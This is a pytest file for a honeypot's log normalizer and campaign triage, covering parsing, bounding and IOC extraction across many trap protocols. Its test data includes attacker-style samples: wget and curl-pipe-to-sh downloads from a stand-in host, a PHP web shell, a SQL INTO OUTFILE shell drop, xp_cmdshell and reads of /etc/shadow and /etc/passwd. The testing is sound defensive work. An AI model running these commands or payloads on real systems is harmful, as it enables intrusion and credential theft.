import base64
import hashlib
import json

import pytest
from agent_fakes import T0, b64, ssh_session, trap_event, ts, write_log

from agents import normevent
from agents.normevent import MAX_LONG, MAX_TEXT, decode_command, normalize, unescape
from agents.playbooks import derive_facts
from agents.sessions import parse_log
from agents.triage import IocType, deterministic_campaign, extract_iocs
from listeners.events import EventWriter, clean

SHA = hashlib.sha256(b"synthetic upload").hexdigest()


def listener(protocol: str, event: str, message: str, minutes: float = 0, **fields) -> dict:
    """A line exactly as a listener writes it (through ListenerEvent and clean())."""
    writer = EventWriter(None, sensor_name="t")
    fields.setdefault("src_port", 40000)
    fields.setdefault("dst_port", 8080)
    fields.setdefault("task_name", f"{protocol}-1")
    fields.setdefault("src_ip", "192.0.2.10")
    assert writer.emit(timestamp=ts(minutes), sensor_protocol=protocol, event=event,
                       message=message, **fields) is not None
    return writer.events[-1]


def ssh(message: str, minutes: float = 0, **fields) -> dict:
    rec = {"timestamp": ts(minutes), "level": "INFO", "task_name": "session-a",
           "src_ip": "203.0.113.7", "src_port": 50000, "dst_ip": "10.0.0.5", "dst_port": 22,
           "message": message, "sensor_name": "t", "sensor_protocol": "ssh"}
    rec.update(fields)
    return json.loads(json.dumps(rec))


def subset(record: dict, **expected) -> None:
    for key, value in expected.items():
        assert record.get(key) == value, (key, record.get(key), value)


def check_bounded(record: dict) -> None:
    for key, value in record.items():
        assert isinstance(key, str)
        assert isinstance(value, (str, int, bool)), (key, value)
        if isinstance(value, str):
            assert value != "" and len(value) <= MAX_LONG, key


# ---- un-escaping ----------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "plain", "back\\slash", "\\\\server\\share", "tab\there", "crlf\r\n", "nul\x00byte",
    "del\x7f", "c1\x85\x9f", "\\x41 typed as text", "é ünïcode 🙂", "\\", "\\x", "\\x0",
    "mixed \\ \x1b[31m red \\x1b",
])
def test_unescape_inverts_clean(text):
    assert unescape(clean(text)) == text


def test_unescape_drops_an_escape_cut_at_the_cap():
    # clean() caps at 512 characters after escaping, which can cut "\x01" or "\\" in half.
    cut = clean("a" + "\x01" * 300)
    assert len(cut) == 512 and cut.endswith("\\x0")
    assert unescape(cut) == "a" + "\x01" * 127
    cut = clean("a" + "\\" * 600)
    assert cut.endswith("\\") and unescape(cut) == "a" + "\\" * 255


def test_unescape_keeps_what_clean_never_writes():
    assert unescape("\\q") == "\\q"
    assert unescape("\\x41") == "\\x41"       # printable: clean() never writes it escaped
    assert unescape("\\xZZ") == "\\xZZ"


def test_bytes_cleaned_with_backslashreplace_stay_as_text():
    # An undecodable byte reaches the log as the text \xff, the same as a typed one.
    assert unescape(clean(b"\xff")) == "\\xff"


# ---- SSH -------------------------------------------------------------------------------------

def test_ssh_lines():
    base = dict(protocol="ssh", session="session-a", src_ip="203.0.113.7", src_port=50000,
                dst_ip="10.0.0.5", dst_port=22, sensor="t")
    subset(normalize(ssh("SSH connection received")), event="connection",
           time=T0.isoformat(timespec="milliseconds"), **base)
    start = normalize(ssh("User attempting to authenticate", username="root"))
    subset(start, event="auth_start", username="root")
    assert "success" not in start and "password" not in start
    subset(normalize(ssh("Authentication success", username="root", password="toor")),
           event="auth_attempt", username="root", password="toor", success=True)
    subset(normalize(ssh("Authentication failed", username="admin", password="x\\y")),
           event="auth_attempt", password="x\\y", success=False)    # SSH values are not escaped
    subset(normalize(ssh("SSH client version", client="SSH-2.0-Go")), event="client_version",
           client="SSH-2.0-Go")
    subset(normalize(ssh("User input", details=b64("wget http://198.51.100.9/x.sh"),
                         interactive=True)),
           event="command", command="wget http://198.51.100.9/x.sh")
    reply = normalize(ssh("LLM response", details=b64("root\n$ ")))
    assert reply["event"] == "response" and "command" not in reply
    summary = normalize(ssh("Session summary", details="Judgement: MALICIOUS",
                            judgement="MALICIOUS"))
    assert summary["event"] == "summary" and "command" not in summary
    subset(normalize(ssh("Session timeout", reason="idle")), event="limit")
    subset(normalize(ssh("Budget exceeded", reason="tokens")), event="limit")
    subset(normalize(ssh("SSH connection closed")), event="close")
    subset(normalize(ssh("SSH connection error", error="reset")), event="error")
    assert "event" not in normalize(ssh("Something new"))


def test_ssh_command_decoding_is_strict_and_bounded():
    assert decode_command("not base64!") is None
    assert decode_command(b64("ok") + "=") is None
    assert decode_command(123) is None
    assert decode_command("") is None
    # A command longer than the cap keeps its start, so padding cannot hide it from a rule.
    padded = base64.b64encode(b"cat /etc/shadow #" + b"A" * 20_000).decode()
    kept = decode_command(padded)
    assert kept.startswith("cat /etc/shadow #") and len(kept) <= normevent.MAX_LONG
    assert decode_command(base64.b64encode(b"\xff\xfeid").decode()) == "��id"
    long = decode_command(b64("x" * 6000))
    assert long == "x" * MAX_LONG
    rec = normalize(ssh("User input", details="%%%"))
    assert rec["event"] == "command" and "command" not in rec


# ---- listeners ------------------------------------------------------------------------------

def test_telnet():
    subset(normalize(listener("telnet", "auth_attempt", "Authentication attempt",
                              username="root", password="vizxv", success=False)),
           protocol="telnet", event="auth_attempt", username="root", password="vizxv",
           success=False, src_ip="192.0.2.10", src_port=40000, dst_port=8080, session="telnet-1")
    typed = "echo -e '\\x41' \x1b[A; cat /proc/cpuinfo"
    rec = normalize(listener("telnet", "command", "Telnet input",
                             data={"input": typed, "response": "x\\x0d\\x0a", "persona": True}))
    subset(rec, event="command", command=typed, message="Telnet input")
    for event in ("connection", "close", "limit", "notice"):
        assert normalize(listener("telnet", event, event))["event"] == event


def test_http():
    rec = normalize(listener(
        "http", "command", "POST /upload.php", client="curl/8.0 \\ test", username="admin",
        data={"method": "POST", "path": "/upload.php", "query": "a=1&b=%00", "status": 200,
              "host": "www.example.com", "site": "shop", "referer": "http://www.example.com/",
              "content_type": "multipart/form-data; boundary=x", "origin": "http://example.org",
              "x_forwarded_for": "198.51.100.4", "body": "<?php system($_GET['c']); ?>\r\n",
              "body_bytes": 30, "upload_names": "shell.php/readme.txt", "upload_files": 2,
              "signal": "path_traversal_probe"}))
    subset(rec, protocol="http", event="command", http_method="POST", http_path="/upload.php",
           http_query="a=1&b=%00", http_status=200, http_host="www.example.com",
           http_user_agent="curl/8.0 \\ test", client="curl/8.0 \\ test", username="admin",
           http_referer="http://www.example.com/", http_origin="http://example.org",
           http_content_type="multipart/form-data; boundary=x",
           http_x_forwarded_for="198.51.100.4",
           http_body="<?php system($_GET['c']); ?>\r\n", file_name="shell.php", site="shop",
           signal="path_traversal_probe")
    assert "command" not in rec
    login = normalize(listener("http", "auth_attempt", "Authentication attempt",
                               username="admin", password="admin123", success=False,
                               client="Mozilla/5.0"))
    subset(login, event="auth_attempt", username="admin", password="admin123", success=False)
    err = normalize(listener("http", "error", "Malformed HTTP request",
                             data={"reason": "bad_request_line"}))
    assert err["event"] == "error" and "http_method" not in err


def test_ftp():
    subset(normalize(listener("ftp", "command", "FTP command", username="anonymous",
                              data={"input": "STOR x.bin\r\n", "cmd": "STOR"})),
           event="command", command="STOR x.bin", ftp_cmd="STOR", username="anonymous")
    upload = normalize(listener("ftp", "command", "FTP upload", data={
        "cmd": "STOR", "path": "/pub/x.bin", "filename": "x.bin", "size": 16, "sha256": SHA,
        "stored": True, "high_signal": True, "signal": "ftp_upload"}))
    subset(upload, file_name="x.bin", file_sha256=SHA, file_size=16, signal="ftp_upload")
    cut = normalize(listener("ftp", "command", "FTP upload", data={
        "cmd": "STOR", "path": "/pub/x.bin", "size": 16, "sha256": SHA, "stored": True,
        "truncated": True}))
    assert "file_sha256" not in cut and cut["file_name"] == "x.bin"
    subset(normalize(listener("ftp", "command", "FTP download",
                              data={"cmd": "RETR", "path": "/pub/backup.tar.gz", "size": 99})),
           file_name="backup.tar.gz", file_size=99, ftp_cmd="RETR")
    subset(normalize(listener("ftp", "command", "FTP delete", data={
        "cmd": "DELE", "path": "/pub/a.txt", "filename": "a.txt", "deleted": True})),
        file_name="a.txt")
    subset(normalize(listener("ftp", "auth_attempt", "Authentication attempt",
                              username="ftp", password="ftp", success=True)), success=True)


def test_s3():
    put = normalize(listener("s3", "command", "PutObject backups/db.sql", client="aws-cli/2.15",
                             username="AKIAEXAMPLE", data={
                                 "operation": "PutObject", "method": "PUT", "status": 200,
                                 "command": "PutObject /backups/db.sql -> 200",
                                 "bucket": "backups", "key": "dumps/db.sql",
                                 "path": "/backups/dumps/db.sql", "query": "",
                                 "host": "s3.example.com", "size": 16, "sha256": SHA,
                                 "stored": True}))
    subset(put, s3_operation="PutObject", s3_bucket="backups", s3_key="dumps/db.sql",
           file_name="db.sql", file_sha256=SHA, file_size=16, http_method="PUT",
           http_path="/backups/dumps/db.sql", http_status=200, http_host="s3.example.com",
           http_user_agent="aws-cli/2.15", username="AKIAEXAMPLE")
    assert "command" not in put and "http_query" not in put
    get = normalize(listener("s3", "command", "GetObject backups/db.sql", data={
        "operation": "GetObject", "method": "GET", "status": 200, "bucket": "backups",
        "key": "db.sql", "sha256": SHA, "stored": True}))
    assert "file_sha256" not in get                # only a PutObject captures bytes
    login = normalize(listener("s3", "auth_attempt", "Authentication attempt",
                               username="AKIAEXAMPLE", success=False,
                               data={"method": "AWS4-HMAC-SHA256", "path": "/"}))
    assert login["event"] == "auth_attempt" and "http_method" not in login


def test_smtp():
    subset(normalize(listener("smtp", "command", "SMTP command",
                              data={"input": "MAIL FROM:<a@example.net>\r\n", "cmd": "MAIL"})),
           smtp_cmd="MAIL", command="MAIL FROM:<a@example.net>", mail_from="a@example.net")
    subset(normalize(listener("smtp", "command", "SMTP command",
                              data={"input": "RCPT TO:<b@example.org>", "cmd": "RCPT"})),
           mail_rcpt="b@example.org")
    subset(normalize(listener("smtp", "command", "SMTP relay attempt", data={
        "cmd": "RCPT", "rcpt": "c@example.com", "mail_from": "a@example.net",
        "signal": "smtp_relay_attempt", "high_signal": True})),
        mail_rcpt="c@example.com", mail_from="a@example.net", signal="smtp_relay_attempt")
    data = normalize(listener("smtp", "command", "SMTP message accepted", data={
        "cmd": "DATA", "mail_from": "a@example.net", "recipients": "b@example.org,c@example.org",
        "rcpt_count": 2, "size": 100, "sha256": SHA, "subject": "Invoice\x07 #1"}))
    subset(data, mail_rcpt="b@example.org,c@example.org", mail_subject="Invoice\x07 #1",
           mail_sha256=SHA)
    subset(normalize(listener("smtp", "auth_attempt", "Authentication attempt",
                              username="info", password="pass", client="mail.example.net",
                              success=False, data={"mechanism": "PLAIN"})),
           client="mail.example.net", password="pass")


def test_sip():
    common = {"method": "INVITE", "uri": "sip:011972599123456@192.0.2.1",
              "from": "<sip:100@192.0.2.1>;tag=1", "to": "<sip:011972599123456@192.0.2.1>",
              "contact": "<sip:100@198.51.100.7>"}
    rec = normalize(listener("sip", "invite", "SIP INVITE", client="friendly-scanner",
                             username="100", transport="udp",
                             data={**common, "dialed": "011972599123456", "registered": True}))
    subset(rec, event="invite", sip_method="INVITE", sip_uri=common["uri"],
           sip_from=common["from"], sip_to=common["to"], sip_contact=common["contact"],
           sip_dialed="011972599123456", client="friendly-scanner", transport="udp")
    subset(normalize(listener("sip", "options", "SIP OPTIONS",
                              data={**common, "method": "OPTIONS"})),
           event="options", sip_method="OPTIONS")
    subset(normalize(listener("sip", "register", "SIP REGISTER challenged",
                              data={**common, "method": "REGISTER", "stage": "challenge"})),
           event="register", sip_method="REGISTER")


def test_redis():
    subset(normalize(listener("redis", "command", "Redis command", data={
        "cmd": "CONFIG", "input": "CONFIG SET dir /var/spool/cron", "argc": 4})),
        redis_cmd="CONFIG", command="CONFIG SET dir /var/spool/cron")


@pytest.mark.parametrize("protocol", ["postgres", "mysql", "mssql"])
def test_sql_statement(protocol):
    stmt = "SELECT * FROM users WHERE name = 'a\\b'\n-- \x01"
    rec = normalize(listener(protocol, "command", "SQL statement", username="sa", data={
        "statement": stmt, "database": "shop", "dialect": protocol, "result": "rows:1"}))
    subset(rec, event="command", statement=stmt, sql_database="shop", username="sa")
    assert "command" not in rec
    login = normalize(listener(protocol, "auth_attempt", "Authentication attempt",
                               username="sa", password="Password1", client="sqlcmd",
                               success=True, data={"database": "master"}))
    subset(login, client="sqlcmd", sql_database="master", success=True)


def test_mysql_prepare_and_mssql_rpc():
    subset(normalize(listener("mysql", "command", "Prepared statement", data={
        "command": "stmt_prepare", "statement": "SELECT ?", "params": 1})),
        statement="SELECT ?")
    subset(normalize(listener("mssql", "command", "RPC prepare", data={
        "procedure": "sp_prepare", "handle": 1, "statement": "SELECT @p1"})),
        statement="SELECT @p1")
    subset(normalize(listener("mssql", "command", "RPC request", data={
        "procedure": "sp_executesql", "params": 1, "text": "EXEC xp_cmdshell 'whoami'"})),
        statement="EXEC xp_cmdshell 'whoami'")


def test_hl7():
    copy = "MSH|^~\\&|LAB|HOSP|EHR|HOSP|20261101||ADT^A01|1|P|2.5\rPID|1||12345"
    rec = normalize(listener("mllp", "command", "HL7 message", data={
        "size": len(copy), "copy": copy, "parsed": True, "message_type": "ADT^A01",
        "sending_app": "LAB", "sending_facility": "HOSP", "receiving_app": "EHR",
        "receiving_facility": "HOSP", "version": "2.5"}))
    subset(rec, protocol="mllp", event="command", hl7_message=copy, hl7_message_type="ADT^A01",
           hl7_sending_app="LAB", hl7_sending_facility="HOSP", hl7_receiving_app="EHR",
           hl7_receiving_facility="HOSP", hl7_version="2.5")


def test_llm():
    rec = normalize(listener(
        "llm", "command", "POST /api/pull", client="ollama/0.5.7", dst_port=11434, data={
            "method": "POST", "path": "/api/pull", "route": "ollama_pull", "operation": "pull",
            "status": 200, "flavor": "ollama", "command": "pull 10.0.0.9/x:latest",
            "model": "10.0.0.9/x:latest", "signal": "llm_pull_internal",
            "signals": "llm_pull_internal,llm_pull_bare_ip", "high_signal": True,
            "host": "192.0.2.1:11434", "query": "insecure=true",
            "content_type": "application/json", "x_forwarded_for": "198.51.100.4",
            "origin": "http://example.org", "body_bytes": 40}))
    subset(rec, protocol="llm", event="command", http_method="POST", http_path="/api/pull",
           http_query="insecure=true", http_status=200, http_host="192.0.2.1:11434",
           http_user_agent="ollama/0.5.7", client="ollama/0.5.7",
           http_content_type="application/json", http_x_forwarded_for="198.51.100.4",
           http_origin="http://example.org", llm_operation="pull", llm_route="ollama_pull",
           llm_model="10.0.0.9/x:latest", signal="llm_pull_internal",
           signals="llm_pull_internal,llm_pull_bare_ip")
    assert "command" not in rec                    # the trap's summary is not a typed command
    check_bounded(rec)
    err = normalize(listener("llm", "error", "Malformed HTTP request",
                             data={"reason": "bad_request_line", "status": 400}))
    assert err["event"] == "error" and "http_method" not in err and "http_status" not in err


def test_mcp():
    rec = normalize(listener(
        "mcp", "command", "MCP tools/call", client="example-client/1.0", data={
            "method": "tools/call", "command": "tools/call read_file {\"path\": \"/etc/passwd\"}",
            "transport": "streamable_http", "session": "s-9", "signal": "mcp_secret_read",
            "signals": "mcp_secret_read,mcp_tool_call", "high_signal": True,
            "tool": "read_file", "arguments": "{\"path\": \"/etc/passwd\"}", "rpc_id": 3,
            "client_name": "example-client", "client_version": "1.0",
            "protocol_version": "2025-06-18", "http_method": "POST", "path": "/mcp",
            "status": 200, "host": "192.0.2.1:8000", "content_type": "application/json",
            "user_agent": "node-fetch/1.0"}))
    subset(rec, protocol="mcp", event="command", http_method="POST", http_path="/mcp",
           http_status=200, http_host="192.0.2.1:8000", http_user_agent="node-fetch/1.0",
           client="example-client/1.0", http_content_type="application/json",
           mcp_method="tools/call", mcp_tool="read_file", signal="mcp_secret_read",
           signals="mcp_secret_read,mcp_tool_call", session="mcp-1")
    assert rec["transport"] == "tcp"               # the socket's, not the MCP transport
    check_bounded(rec)
    # Without an MCP client name the client is the User-Agent.
    plain = normalize(listener("mcp", "command", "MCP resources/read", client="curl/8.0",
                               data={"method": "resources/read", "resource": "file:///etc/hosts",
                                     "http_method": "POST", "path": "/mcp", "status": 200}))
    subset(plain, http_user_agent="curl/8.0", mcp_method="resources/read",
           mcp_resource="file:///etc/hosts")
    prompt = normalize(listener("mcp", "command", "MCP prompts/get",
                                data={"method": "prompts/get", "prompt": "summarize"}))
    subset(prompt, mcp_prompt="summarize")


@pytest.mark.parametrize("protocol", ["llm", "mcp"])
def test_trap_fields_are_validated_and_bounded(protocol):
    method_key = "method" if protocol == "llm" else "http_method"
    rec = normalize(listener(protocol, "command", "x", data={
        method_key: "POST", "operation": "x" * 500, "route": "a\x01b", "model": "m" * 600,
        "method_name": 1, "tool": "t\x07" * 100, "prompt": ["x"], "resource": {"a": 1},
        "signals": "good_one,BAD,also ok," + ",".join(f"s{i}" for i in range(40)),
        "status": -1}))
    check_bounded(rec)
    assert "http_status" not in rec
    names = rec["signals"].split(",")
    assert names[0] == "good_one" and "BAD" not in names and "also ok" not in names
    assert len(names) <= normevent.MAX_SIGNALS
    if protocol == "llm":
        assert len(rec["llm_operation"]) == normevent.MAX_SHORT
        assert "llm_route" not in rec                     # a control character
        assert len(rec["llm_model"]) == normevent.MAX_NAME
    else:
        assert "mcp_tool" not in rec                       # control characters
        assert len(rec.get("mcp_prompt", "")) <= normevent.MAX_NAME
    junk = normalize({"sensor_protocol": protocol, "event": "command",
                      "data": {"signals": 5, "model": 1, "tool": None, "method": ["GET"]}})
    assert junk == {"protocol": protocol, "event": "command"}


# ---- hostile input --------------------------------------------------------------------------

@pytest.mark.parametrize("rec", [
    None, [], "text", 42, {}, {"sensor_protocol": 5}, {"sensor_protocol": "x" * 100},
    {"sensor_protocol": "bad proto"},
])
def test_not_an_event_gives_an_empty_record(rec):
    assert normalize(rec) == {}


def test_wrong_types_and_missing_keys_are_left_out():
    rec = normalize({"sensor_protocol": "http", "event": "command", "timestamp": "yesterday",
                     "src_ip": ["192.0.2.1"], "src_port": "80", "dst_port": True,
                     "username": 7, "password": None, "client": {"a": 1}, "success": "yes",
                     "data": {"method": 1, "path": ["/"], "status": "200", "body": b"x".hex(),
                              "upload_names": 3}})
    assert rec == {"protocol": "http", "event": "command", "http_body": "78"}
    for data in (None, [1, 2], "data", 7):
        rec = normalize({"sensor_protocol": "ftp", "event": "command", "data": data,
                         "message": "FTP command"})
        assert rec == {"protocol": "ftp", "event": "command", "message": "FTP command"}
    assert normalize({"sensor_protocol": "redis", "event": "pwned"}) == {"protocol": "redis"}
    assert normalize({"sensor_protocol": "ssh", "message": ["User input"]}) == {
        "protocol": "ssh"}
    assert normalize({"sensor_protocol": "ftp", "src_ip": "-", "src_port": 0,
                      "dst_port": 70000}) == {"protocol": "ftp"}


def test_long_and_control_fields_are_bounded():
    huge = "A\x00\\" * 50_000
    rec = normalize({"sensor_protocol": "http", "event": "command", "timestamp": ts(),
                     "task_name": huge, "src_ip": huge, "message": huge, "username": huge,
                     "client": huge, "data": {"method": huge, "path": huge, "body": huge,
                                              "referer": huge, "site": huge}})
    check_bounded(rec)
    assert len(rec["http_method"]) == 16 and len(rec["site"]) == normevent.MAX_SHORT
    assert len(rec["http_path"]) == MAX_LONG and len(rec["username"]) == MAX_TEXT
    ssh_rec = normalize(ssh("Authentication failed", username=huge, password=huge,
                            task_name=huge))
    check_bounded(ssh_rec)
    assert ssh_rec["username"] == huge[:MAX_TEXT]   # SSH values are bounded, not un-escaped
    via_writer = normalize(listener("telnet", "command", "Telnet input",
                                    data={"input": "\x00" * 10_000}))
    assert via_writer["command"] == "\x00" * 128


def test_fuzzed_values_never_raise():
    values = [None, True, -1, 0, 2**70, 1.5, "", "\\", "\\x", "\\x0", "\\xzz", "\ud800",
              "x" * 100_000, [], {}, {"k": "v"}, ["a"], b"\x00".hex()]
    keys = ["timestamp", "task_name", "src_ip", "src_port", "dst_port", "message", "username",
            "password", "client", "success", "details", "transport", "sensor_name", "event"]
    data_keys = ["input", "statement", "text", "method", "path", "query", "status", "host",
                 "body", "referer", "upload_names", "cmd", "filename", "size", "sha256",
                 "stored", "operation", "bucket", "key", "mail_from", "rcpt", "recipients",
                 "subject", "uri", "from", "to", "dialed", "copy", "message_type", "database"]
    for protocol in ["ssh", "telnet", "http", "ftp", "s3", "smtp", "sip", "redis", "postgres",
                     "mysql", "mssql", "mllp", "unknown"]:
        for value in values:
            rec = {"sensor_protocol": protocol, **{k: value for k in keys},
                   "data": {k: value for k in data_keys}}
            if protocol == "ssh":
                rec.pop("event")
            check_bounded(normalize(rec))
            check_bounded(normalize({**rec, "data": value}))


# ---- SQL statements in campaigns ------------------------------------------------------------

def _sql_campaign(tmp_path, lines):
    path = write_log(tmp_path / "log.jsonl", lines)
    return [c for c in parse_log(path).campaigns.values()][0]


def test_campaign_commands_hold_sql_statements(tmp_path):
    lines = [trap_event("mysql", "auth_attempt", "192.0.2.60", "mysql-1", minutes=1,
                        username="root", password="root", success=True)]
    for i, stmt in enumerate(["SELECT user, authentication_string FROM mysql.user",
                              "SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE "
                              "'/var/www/html/s.php'"]):
        lines.append(trap_event("mysql", "command", "192.0.2.60", "mysql-1", minutes=2 + i,
                                message="SQL statement",
                                data={"statement": stmt, "result": "rows:1"}))
    lines.append(trap_event("mysql", "command", "192.0.2.60", "mysql-1", minutes=4,
                            message="Prepared statement",
                            data={"command": "stmt_prepare", "statement": "SELECT ?"}))
    lines.append(trap_event("mysql", "command", "192.0.2.60", "mysql-1", minutes=5,
                            message="COM_PING", data={"command": "ping"}))
    camp = _sql_campaign(tmp_path, lines)
    assert camp.commands == [
        "SELECT user, authentication_string FROM mysql.user",
        "SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE '/var/www/html/s.php'",
        "SELECT ?", "ping"]
    assert camp.post_login == camp.commands


def test_old_style_sql_line_still_parses(tmp_path):
    lines = [trap_event("postgres", "command", "192.0.2.61", "postgres-1", minutes=1,
                        message="SQL statement", data={"result": "rows:1"}),
             trap_event("postgres", "command", "192.0.2.61", "postgres-1", minutes=2,
                        message="SQL statement", data={"statement": 5}),
             trap_event("postgres", "command", "192.0.2.61", "postgres-1", minutes=3,
                        message="SQL statement", data={"statement": ""})]
    assert _sql_campaign(tmp_path, lines).commands == ["SQL statement"] * 3


def test_statement_outside_sql_is_not_the_command(tmp_path):
    lines = [trap_event("redis", "command", "192.0.2.62", "redis-1", minutes=1,
                        message="Redis command",
                        data={"input": "INFO", "statement": "not a sql field"})]
    assert _sql_campaign(tmp_path, lines).commands == ["INFO"]


def test_sql_campaign_iocs_skip_dotted_table_names(tmp_path):
    lines = [trap_event("postgres", "command", "192.0.2.63", "postgres-1", minutes=m,
                        message="SQL statement", data={"statement": stmt})
             for m, stmt in enumerate([
                 "SELECT * FROM mysql.user", "SELECT * FROM sys.databases",
                 "UPDATE users SET pw = 'e10adc3949ba59abbe56e057f20f883e'",
                 "COPY t FROM PROGRAM 'curl -s http://bad.example.com/x.sh | sh'",
                 "COPY t FROM PROGRAM 'wget 203.0.113.9/y'"])]
    record = deterministic_campaign(_sql_campaign(tmp_path, lines), [])
    found = {(i.type, i.value) for i in record.iocs}
    assert (IocType.URL, "http://bad.example.com/x.sh") in found
    assert (IocType.DOMAIN, "bad.example.com") in found
    assert (IocType.IPV4, "203.0.113.9") in found
    assert not {v for t, v in found if t == IocType.DOMAIN} - {"bad.example.com"}
    assert not {t for t, _ in found} & {IocType.MD5, IocType.SHA1, IocType.SHA256}
    assert record.command_sample[0] == "SELECT * FROM mysql.user"
    # Other text keeps bare domains and hashes.
    other = {i.type for i in extract_iocs(["ping bad.example.com",
                                           "echo e10adc3949ba59abbe56e057f20f883e"])}
    assert {IocType.DOMAIN, IocType.MD5} <= other


@pytest.mark.parametrize("statement, sensitive", [
    ("SELECT version()", False), ("SELECT * FROM patients LIMIT 10", True)])
def test_sensitive_data_fact_reads_the_statement(tmp_path, statement, sensitive):
    # The text "SQL statement" matched the word "statement" for every SQL campaign.
    lines = [trap_event("postgres", "command", "192.0.2.64", "postgres-1", minutes=1,
                        message="SQL statement", data={"statement": statement})]
    record = deterministic_campaign(_sql_campaign(tmp_path, lines), [])
    assert derive_facts(record)["sensitive_data_access"] is sensitive
